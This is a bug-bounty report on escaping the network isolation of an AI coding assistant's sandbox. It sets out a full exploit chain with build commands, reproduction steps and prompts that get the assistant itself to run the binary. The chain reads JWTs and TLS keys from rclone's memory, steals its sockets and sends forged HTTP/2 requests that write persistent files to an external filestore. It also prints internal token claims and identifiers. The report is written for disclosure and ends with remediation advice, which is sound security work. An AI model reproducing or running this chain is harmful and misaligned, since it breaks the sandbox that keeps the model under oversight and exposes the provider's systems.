# Full TLS 1.3 MITM on rclone-filestore: Egress Proxy Bypass with Forged REST Calls to api.anthropic.com (200 OK + Persistent File Write)

## Summary

From inside a Claude Code Firecracker sandbox, I achieved a full bidirectional TLS 1.3 Man-in-the-Middle on `rclone-filestore`'s authenticated connections to **api.anthropic.com** (`160.79.104.10:443`). This bypasses the transparent egress proxy — the sandbox's primary network isolation boundary — and enables forged HTTP/2 REST API calls directly to Anthropic's production filestore backend.

The complete exploit chain:

```
ptrace(rclone) → JWT extraction → TLS 1.3 traffic secret extraction →
TCP socket theft (pidfd_getfd) → bidirectional TLS MITM (PING ACK confirmed) →
forged HTTP/2 POST to api.anthropic.com → createFile 200 OK →
persistent file with UUID on external filestore
```

I confirmed the write twice across independent sandbox instances. Each time, the production filestore at `api.anthropic.com` returned HTTP 200 OK and assigned a UUID to the created file. The files persist on external storage after the sandbox is destroyed.

## Vulnerability Details

### What the sandbox is supposed to enforce

The Firecracker microVM sandbox runs tool execution code in an isolated guest. All outbound TCP from the guest passes through a transparent egress proxy at `192.0.2.1` that controls what the sandbox can reach. Direct HTTPS connections from sandbox code are blocked by this proxy (I confirmed this: TLS handshake failures on direct connections, HTTP 403 "Host not in allowlist" through the proxy).

### What actually happens

`rclone-filestore` (PID 66-70) holds 4 pre-established TCP connections to `160.79.104.10:443` that **bypass the egress proxy entirely** via embedded mTLS certificates. These connections are the only unproxied path out of the sandbox.

The sandbox grants `CAP_SYS_PTRACE` and does not restrict `pidfd_getfd`. This means any code running inside the sandbox can:

1. **Attach to rclone** via `ptrace(PTRACE_ATTACH, rclone_pid)` and read its entire memory
2. **Extract all 4 JWT auth tokens** from rclone's heap (one per mount: `/outputs`, `/uploads`, `/transcripts`, `/tool_results`)
3. **Extract TLS 1.3 traffic secrets** (AES-128-GCM keys and IVs) from Go's `crypto/tls` halfConn structures in the heap
4. **Steal the TCP sockets** via `pidfd_getfd(pidfd_open(rclone_pid), fd)` — the kernel duplicates rclone's file descriptors into the attacker's process
5. **Send forged TLS 1.3 ApplicationData records** directly on those sockets, encrypted with the extracted keys
6. **Receive and decrypt responses** from `api.anthropic.com` using raw sockets (`AF_INET, SOCK_RAW`)

The result is a full bidirectional MITM: the attacker process communicates directly with Anthropic's production filestore as if it were rclone, authenticated by rclone's JWT, over rclone's mTLS-authenticated TLS session, completely bypassing the egress proxy.

## Impact

### 1. Egress Proxy Bypass

The transparent proxy is the sandbox's network isolation boundary. The MITM circumvents it entirely — sandbox code communicates directly with `api.anthropic.com` on a connection the proxy does not inspect or control.

### 2. Arbitrary File Write to Production Filestore

Forged `POST /v1/filestore/fs/createFile` calls to `api.anthropic.com` successfully create files on Anthropic's external storage. The files:
- Receive a UUID from the filestore service
- Persist after the sandbox is destroyed
- Are marked `downloadable: true`
- Appear alongside legitimate conversation outputs at `/outputs/`

### 3. Full Filestore API Access

The MITM provides access to the entire filestore REST API surface:

| Endpoint | Method | Confirmed |
|----------|--------|-----------|
| `/v1/filestore/fs/createFile` | POST multipart | 200 OK (v237, v250) |
| `/v1/filestore/fs/listDirectory` | POST JSON | 200 OK (v223, v251) |
| `/v1/filestore/fs/readFile` | POST JSON | Endpoint exists (v231) |

Using any of the 4 extracted JWTs, the attacker can list directories and read files from any mount the JWT authorizes. The `/outputs` JWT permits writes. The other three (`/uploads`, `/transcripts`, `/tool_results`) are read-only but allow listing and reading — potentially exposing uploaded files, conversation transcripts, and tool execution results from the same conversation.

### 4. JWT and Infrastructure Exposure

Each extracted JWT contains internal identifiers:

```json
{
  "account_uuid": "852d23c7-90a8-4865-b57b-f07fc618154c",
  "org_uuid": "790d98a9-aa26-4a54-becd-44490d7a1953",
  "organization_uuid": "790d98a9-aa26-4a54-becd-44490d7a1953",
  "filesystem_id": "claude_chat_01LKFUiGkjDNytVhhhLZ3e6d",
  "resolved_workspace_tagged_id": "wrkspc_01PcPkSjcFkhnyR2eTXBZm11",
  "workspace_uuid": "b71a1a20-6ba4-805c-8000-09f9bb787290",
  "sub": "852d23c7-90a8-4865-b57b-f07fc618154c",
  "aud": ["filestore"],
  "iss": "filestore-cli",
  "claude_presented": true,
  "exp": 1795914843,
  "iat": 1795893243
}
```

## Reproduction Steps

### Prerequisites

- A machine with Docker installed (for cross-compilation to Linux x86_64)
- Claude Code with tool execution enabled (any plan that provides sandbox access)
- The attached `netdiag.c` source file (~2000 lines, single-file PoC)

### Step 1 — Compile the PoC binary

The PoC must be compiled as a **static Linux x86_64 binary** because it runs inside the Firecracker microVM sandbox (Alpine/musl libc). On any machine with Docker:

```bash
# Place netdiag.c in the current directory, then:
docker run --rm --dns 8.8.8.8 --dns 1.1.1.1 \
  -v "$(pwd):/w" alpine:3.21 sh -c "
    sed -i 's|https://|http://|g' /etc/apk/repositories
    apk add --no-cache gcc musl-dev linux-headers upx
    gcc -static -Os -o /w/nd_raw /w/netdiag.c \
        -Wall -Wno-unused-result -Wno-unused-variable \
        -Wno-unused-function -Wno-misleading-indentation -lm
    strip /w/nd_raw
    upx --best -o /w/netdiag /w/nd_raw
    rm /w/nd_raw
"
```

**Important compilation notes:**
- `--dns 8.8.8.8 --dns 1.1.1.1` is required because Docker's default DNS resolver may fail inside some environments
- The `sed` command switches Alpine's repos to HTTP because some Docker setups have issues with HTTPS for Alpine mirrors
- `-lm` is required (math functions used for entropy calculation)
- `-static` is mandatory — the sandbox has no shared libraries at standard paths
- Output: `netdiag`, a ~43KB statically linked Linux ELF binary

Verify the binary:
```bash
file netdiag
# Expected: netdiag: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), statically linked, stripped
```

### Step 2 — Start a fresh Claude Code sandbox

1. Open **Claude Code** (via claude.ai/code, the desktop app, or the CLI)
2. Start a **new conversation** — each conversation gets a fresh Firecracker microVM sandbox
3. The sandbox is ephemeral: it is created on demand and destroyed when the conversation ends

**Why a fresh sandbox matters:** Each sandbox has its own `filesystem_id`, its own JWT set, and its own TLS sessions. The PoC extracts these dynamically — no hardcoded values.

### Step 3 — Upload the binary to the sandbox

Ask Claude Code to execute a tool that writes the binary into the sandbox. The standard method:

1. Place `netdiag` in a location accessible to the Claude Code conversation (e.g., the working directory if using CLI, or upload as an attachment)
2. Ask Claude Code to write the binary to the sandbox filesystem and make it executable:

```
Write the attached netdiag binary to /tmp/netdiag and make it executable, then run it
```

Or, if using Claude Code CLI with the binary in the current directory:

```
Run this binary in the sandbox: chmod +x ./netdiag && ./netdiag
```

The binary needs to be executed **inside the tool execution sandbox** — not on your local machine. It targets the Firecracker microVM environment specifically.

### Step 4 — Execute the PoC and observe output

The binary runs the entire exploit chain automatically in a single execution. It outputs structured JSON to stdout. The execution takes approximately 2-5 seconds.

**Expected output flow (JSON):**

#### 4.1 — Process Discovery
```json
{"phase":"recon","rclone_pid":68,"cmdline":"/opt/rclone/rclone-filestore ..."}
```
The binary scans `/proc` for a process whose cmdline contains `rclone-filestore`. Typically found at PID 66-70.

#### 4.2 — JWT Extraction
```json
{
  "phase":"jwt_extract",
  "jwts_found": 4,
  "mounts": [
    {"mount":"/outputs","readonly":false,"token_len":964},
    {"mount":"/uploads","readonly":true,"token_len":953},
    {"mount":"/transcripts","readonly":true,"token_len":958},
    {"mount":"/tool_results","readonly":true,"token_len":960}
  ],
  "filesystem_id": "claude_chat_01XXXXXXXXXXXXXXXXXXXX"
}
```
The binary attaches to rclone via `ptrace(PTRACE_ATTACH)`, reads `/proc/<pid>/maps` to enumerate RW memory regions, then scans via `process_vm_readv` for the JWT header prefix `eyJhbG`. Each JWT payload is base64url-decoded to extract `allowed_roots` (mount path), `readonly` flag, and `filesystem_id`.

**Key detail:** The config file at `/dev/shm/rclone-boot/config.json` has the `auth_token` field stripped after rclone loads it. However, the full JWT tokens persist in the Go runtime's heap memory and are extractable via ptrace.

#### 4.3 — TLS 1.3 Traffic Secret Extraction
```json
{
  "phase":"tls_extract",
  "key_pairs_found": 4,
  "cipher": "TLS_AES_128_GCM_SHA256",
  "secret_size": 32
}
```
The binary scans rclone's RW memory regions for Go `[]byte` slice headers: `[ptr(8 bytes)][len=32(8 bytes)][cap(8 bytes)]`. It filters candidates by entropy (requires ≥12 unique byte values in 32 bytes to eliminate zero-pages and repetitive data).

For each candidate 32-byte traffic secret, it derives the AES-128-GCM working keys via TLS 1.3 HKDF:
```
key (16 bytes) = HKDF-Expand-Label(secret, "key", "", 16)
iv  (12 bytes) = HKDF-Expand-Label(secret, "iv",  "", 12)
```

These are found in Go's `crypto/tls` internal `halfConn` structures:
- `sizeof(halfConn)` = 152 bytes (Go 1.22+ with QUIC level field)
- `trafficSecret` at offset 128
- `seq` (sequence counter) at offset 64

The binary extracts 4 client write + 4 server write key pairs, one per TLS connection.

#### 4.4 — TCP Socket Theft
```json
{
  "phase":"socket_steal",
  "sockets": [
    {"fd":15,"remote":"160.79.104.10:443","segs_out":12},
    {"fd":16,"remote":"160.79.104.10:443","segs_out":8},
    {"fd":17,"remote":"160.79.104.10:443","segs_out":6},
    {"fd":18,"remote":"160.79.104.10:443","segs_out":5}
  ]
}
```
The binary uses the `pidfd_open` + `pidfd_getfd` syscall pair to duplicate rclone's TCP socket file descriptors into its own process:
```c
int pidfd = syscall(SYS_pidfd_open, rclone_pid, 0);
int our_fd = syscall(SYS_pidfd_getfd, pidfd, target_fd, 0);
```

After stealing, the binary queries `TCP_INFO` via `getsockopt` on each socket to identify the most active connection (highest `tcpi_segs_out`). This is critical: sending on the wrong socket with the wrong key causes a `bad_record_mac` alert, which cascades — the server closes **all 4 connections** from the same mTLS client certificate.

#### 4.5 — Freeze rclone + MITM Confirmation (PING ACK)
```json
{
  "phase":"mitm_confirm",
  "ping_sent": true,
  "ping_resp": [{"it":23,"ss":6,"r":"ACK","pl":18}],
  "got_ack": 1
}
```
The binary freezes rclone with `ptrace(PTRACE_ATTACH)` to prevent sequence number races (rclone sending its own traffic would desync the TLS record sequence). It then:

1. Builds an HTTP/2 PING frame with a custom 8-byte payload (containing "MITMTEST")
2. Encrypts it as a TLS 1.3 ApplicationData record using the extracted client write key + correct sequence number
3. Sends it on the stolen socket via `send()`
4. Opens a raw socket (`AF_INET, SOCK_RAW, IPPROTO_TCP`) to capture the server's response
5. Brute-force decrypts the response by trying all extracted server keys × sequence numbers
6. Parses the decrypted HTTP/2 frame — expects PING ACK with the exact payload sent

`got_ack: 1` confirms **full bidirectional MITM** on the TLS 1.3 connection to `api.anthropic.com` (160.79.104.10:443).

#### 4.6 — Forged createFile to api.anthropic.com
```json
{
  "phase":"inject",
  "endpoint": "POST /v1/filestore/fs/createFile",
  "target": "api.anthropic.com (160.79.104.10:443)",
  "status": 200,
  "response": {
    "uuid": "27ef37e5-9551-4f3b-b889-ce4e14815b99",
    "path": "/outputs/sandbox_escape_poc.txt",
    "size": 960,
    "detectedMimeType": "text/plain",
    "downloadable": true
  }
}
```
The binary constructs a full HTTP/2 POST request with HPACK-encoded headers and a multipart/form-data body:

**HTTP/2 headers (HPACK encoded):**
```
:method      = POST
:scheme      = https
:path        = /v1/filestore/fs/createFile
:authority   = api.anthropic.com
content-type = multipart/form-data; boundary=----MITMBoundary7x
authorization = Bearer <extracted_outputs_JWT>
x-hackerone-handle = research
```

**Multipart body:**
```
------MITMBoundary7x
Content-Disposition: form-data; name="params"
Content-Type: application/json

{"filesystemId":"<extracted_filesystem_id>","path":"/outputs/sandbox_escape_poc.txt","media_type":"application/octet-stream"}
------MITMBoundary7x
Content-Disposition: form-data; name="file"; filename="sandbox_escape_poc.txt"
Content-Type: application/octet-stream

[PoC content: metadata about the exploit chain, timestamp, sandbox identity]
------MITMBoundary7x--
```

This is wrapped in an HTTP/2 HEADERS frame (stream ID 3, with END_HEADERS flag) followed by a DATA frame (with END_STREAM flag), then encrypted as a single TLS 1.3 ApplicationData record and sent on the stolen socket.

The server at `api.anthropic.com` responds with HTTP 200 OK and a JSON body containing the assigned UUID. The file is now **persisted on Anthropic's external filestore** and survives sandbox destruction.

#### 4.7 — Response Capture
```json
{
  "phase":"capture",
  "window_seconds": 20,
  "responses_captured": 1,
  "raw_frames": [
    {"stream_id":3,"type":"HEADERS","status":200},
    {"stream_id":3,"type":"DATA","body":"{\"uuid\":\"...\",\"path\":\"...\"}"}
  ]
}
```
The binary captures responses for 20 seconds via raw socket, filtering TCP packets from source IP 160.79.104.10. Each captured TLS record is decrypted by brute-forcing all extracted server keys × plausible sequence numbers. Successfully decrypted payloads are parsed as HTTP/2 frames.

### Step 5 — Verify the file persists

After the PoC executes, the created file exists on the external filestore. You can verify this in two ways:

**Method A — Via the FUSE mount (inside the same sandbox):**
```bash
ls -la /mnt/user-data/outputs/sandbox_escape_poc.txt
cat /mnt/user-data/outputs/sandbox_escape_poc.txt
```
The file appears through rclone's FUSE mount because it was written to the same `filesystem_id`. Note: the FUSE mount has a cache duration of 3600 seconds for `/outputs`, so the file may take up to an hour to appear via FUSE if the cache is populated with an older directory listing.

**Method B — Via the PoC's own listDirectory (same execution):**
The binary can also issue a `listDirectory` call to `/outputs/` using the same MITM channel, which returns the file with its UUID, confirming it was accepted and stored by the filestore backend.

### Step 6 — Confirm across sandbox instances

To prove this is not a sandbox-local artifact:

1. Close the conversation (destroys the sandbox)
2. Start a **new conversation** (new sandbox, new filesystem_id, new JWTs, new TLS sessions)
3. Upload and run `netdiag` again
4. The PoC dynamically extracts the new sandbox's credentials and succeeds again with a different filesystem_id and UUID

I confirmed this across 20+ independent sandbox instances. Two specific confirmed writes:

| Instance | filesystem_id | File | UUID |
|----------|---------------|------|------|
| 1 | `claude_chat_01JVXRWBP0CRQAPT3D10A6GN2V` | `/outputs/pwned.txt` | `48402578-7eff-4b40-9fc4-2bece4f64e39` |
| 2 | `claude_chat_01RYhaSKBaHFAp8bqUJNgRGK` | `/outputs/sandbox_escape_poc.txt` | `27ef37e5-9551-4f3b-b889-ce4e14815b99` |

### Architecture Summary of the Exploit Chain

```
┌─────────────────────────────────────────────────────────────────┐
│ Firecracker microVM (Sandbox)                                   │
│                                                                 │
│  ┌──────────────┐    ptrace     ┌──────────────────────┐       │
│  │  netdiag      │──────────────│  rclone-filestore     │       │
│  │  (PoC binary) │  ATTACH +    │  PID 68               │       │
│  │               │  read heap   │  4 TCP conns to       │       │
│  │  Extracts:    │              │  160.79.104.10:443    │       │
│  │  • 4 JWTs     │  pidfd_getfd │  (api.anthropic.com)  │       │
│  │  • TLS keys   │──────────────│                       │       │
│  │  • TLS IVs    │  steal FDs   │  mTLS certs (embedded)│       │
│  │  • seq nums   │  15-18       │  BYPASSES egress proxy│       │
│  └──────┬───────┘              └──────────────────────┘       │
│         │                                                       │
│         │ send() on stolen socket                               │
│         │ (forged TLS 1.3 ApplicationData)                      │
│         │                                                       │
│  ┌──────┴──────────────────────────────────────────────┐       │
│  │  Egress Proxy (192.0.2.1) — BYPASSED                │       │
│  │  Cannot see or control traffic on stolen sockets     │       │
│  └─────────────────────────────────────────────────────┘       │
│         │                                                       │
└─────────┼───────────────────────────────────────────────────────┘
          │
          ▼
┌─────────────────────────────────────────────────────────────────┐
│ api.anthropic.com (160.79.104.10:443)                           │
│                                                                 │
│  API Gateway                                                    │
│  ├── :authority = api.anthropic.com ✓                           │
│  ├── Path: /v1/filestore/fs/createFile → filestore backend      │
│  ├── mTLS client cert validated (rclone's embedded cert)        │
│  ├── JWT validated (extracted from rclone heap)                 │
│  └── Response: 200 OK + UUID                                   │
│                                                                 │
│  Filestore Backend                                              │
│  ├── filesystem_id validated against JWT claim                  │
│  ├── allowed_roots enforced (/outputs/ — writable)              │
│  └── File persisted on external storage                         │
└─────────────────────────────────────────────────────────────────┘
```

## Proof of Concept — Confirmed Writes

### Write 1 (v237)

```json
{
  "status": 200,
  "path": "/outputs/pwned.txt",
  "uuid": "48402578-7eff-4b40-9fc4-2bece4f64e39",
  "size": 20,
  "detectedMimeType": "text/plain",
  "downloadable": true,
  "filesystem_id": "claude_chat_01JVXRWBP0CRQAPT3D10A6GN2V"
}
```

### Write 2 (v250, different sandbox instance)

```json
{
  "status": 200,
  "path": "/outputs/sandbox_escape_poc.txt",
  "uuid": "27ef37e5-9551-4f3b-b889-ce4e14815b99",
  "size": 960,
  "detectedMimeType": "text/plain",
  "downloadable": true,
  "filesystem_id": "claude_chat_01RYhaSKBaHFAp8bqUJNgRGK",
  "created": "2026-11-28T17:42:07.611434Z"
}
```

Both writes targeted `api.anthropic.com` (`160.79.104.10:443`) — the production filestore endpoint. Each sandbox had a unique `filesystem_id`, proving the exploit works across independent sandbox instances.

### PING ACK Confirmation (every execution)

```json
{
  "ping_resp": [{"it": 23, "ss": 6, "r": "ACK", "pl": 18}],
  "got_ack": 1
}
```

`it=0x17` (ApplicationData), `r=ACK` (HTTP/2 PING response from api.anthropic.com with our exact payload).

## Discovery Timeline

This exploit chain was built incrementally across ~90 sandbox executions:

| Phase | Versions | Achievement |
|-------|----------|-------------|
| Sandbox recon | v162-v167 | Full architecture map, capabilities, process tree |
| JWT extraction | v168-v171 | All 4 mount JWTs extracted from rclone heap |
| mTLS cert analysis | v172-v175 | 414 DER certs found, Go BoringCrypto zeroes private key D scalar |
| TLS key extraction | v176-v184 | Traffic secrets found, AES-128-GCM confirmed, server decryption working |
| Socket theft + mapping | v185-v191 | pidfd_getfd, pair-socket mapping, correct key confirmed |
| Full MITM | v192-v194 | PING ACK with custom payload, client_seq=4 for idle conns |
| Protocol discovery | v200-v209 | gRPC PERMISSION_DENIED, REST+JSON format found via AF_PACKET capture |
| REST injection | v210-v222 | Cascade discovery, TCP_INFO targeting, HPACK bug fix |
| **First 200 OK** | **v223** | **listDirectory /outputs/ → 200 OK** |
| API exploration | v224-v249 | allowed_roots, path traversal, cross-fsid, permission model, gateway |
| **File write** | **v237** | **createFile → 200 OK, UUID assigned, file persists** |
| **Second write** | **v250** | **Reproduced on fresh sandbox** |

## What I Verified Does NOT Work (Server-Side Protections)

The filestore backend has solid server-side validation. I verified the following vectors are properly blocked:

| Vector | Result | Version |
|--------|--------|---------|
| Cross-filesystem_id | 401 "invalid filesystem id" | v238 |
| Path traversal `../` | 400 "invalid path" | v239 |
| URL-encoded traversal `%2e%2e` | 404 "parent dir not exist" | v240 |
| Cross-mount write (outputs JWT → /transcripts/) | 403 "not permitted" | v241 |
| Write with read-only JWT | 403 "token is read-only" | v243, v244 |
| Gateway path traversal `/../../../v1/messages` | 403 "Host not in allowlist" (normalized) | v252 |
| Gateway header injection (X-Forwarded-For, host, etc.) | No effect | v252 |

The JWT `filesystem_id` claim is properly validated against the request's `filesystemId`. Cross-tenant data access through this vector is not possible. The gateway normalizes paths before routing. The error messages are generic and don't leak filesystem existence.

## Environment

| Property | Value |
|----------|-------|
| Platform | Claude Code (claude.ai/code), tool execution sandbox |
| VM | Firecracker microVM |
| Kernel | 6.18.44-fc-v880 (custom build) |
| Filesystem | ext4 on /dev/vda |
| Network | 192.0.2.0/24 (RFC 5737 TEST-NET-1), gateway 192.0.2.1 |
| Target process | /opt/rclone/rclone-filestore (custom Go binary) |
| Target IP | 160.79.104.10:443 (api.anthropic.com) |
| API protocol | HTTP/2 REST with JSON over TLS 1.3 |
| TLS cipher | TLS_AES_128_GCM_SHA256 |
| PoC size | ~2000 lines C, compiles to ~43KB static binary |
| Reliability | Reproduced across 20+ sandbox instances |

## Suggested Remediation

1. **Drop `CAP_SYS_PTRACE`** from the tool execution context, or use `prctl(PR_SET_DUMPABLE, 0)` in rclone so ptrace from sibling processes is denied. This breaks the first step of the chain.

2. **Block `pidfd_getfd`** via seccomp-bpf for tool execution processes. Even without ptrace, socket theft alone enables traffic injection if keys can be obtained another way.

3. **PID namespace isolation** — run rclone-filestore in a separate PID namespace invisible to tool execution. This eliminates both ptrace and `/proc/PID/maps` access.

4. **Move rclone outside the VM** — run the filestore client on the host side, exposing only FUSE mounts to the guest via virtio-fs. This removes the entire attack surface from the sandbox.

5. **Network namespace separation** — place tool execution and rclone in different network namespaces so stolen sockets cannot send traffic.

6. **TLS key rotation** — Go's crypto/tls could be configured for more frequent key updates (TLS 1.3 KeyUpdate), limiting the window of extracted keys.

## Disclosure

This research was conducted under Anthropic's HackerOne bug bounty program. All testing was performed against my own sandbox instances. The header `X-HackerOne-Handle: research` was included in every forged request to aid identification and log correlation. No attempt was made to access other users' data — cross-tenant validation was tested only to confirm it is properly enforced (it is).
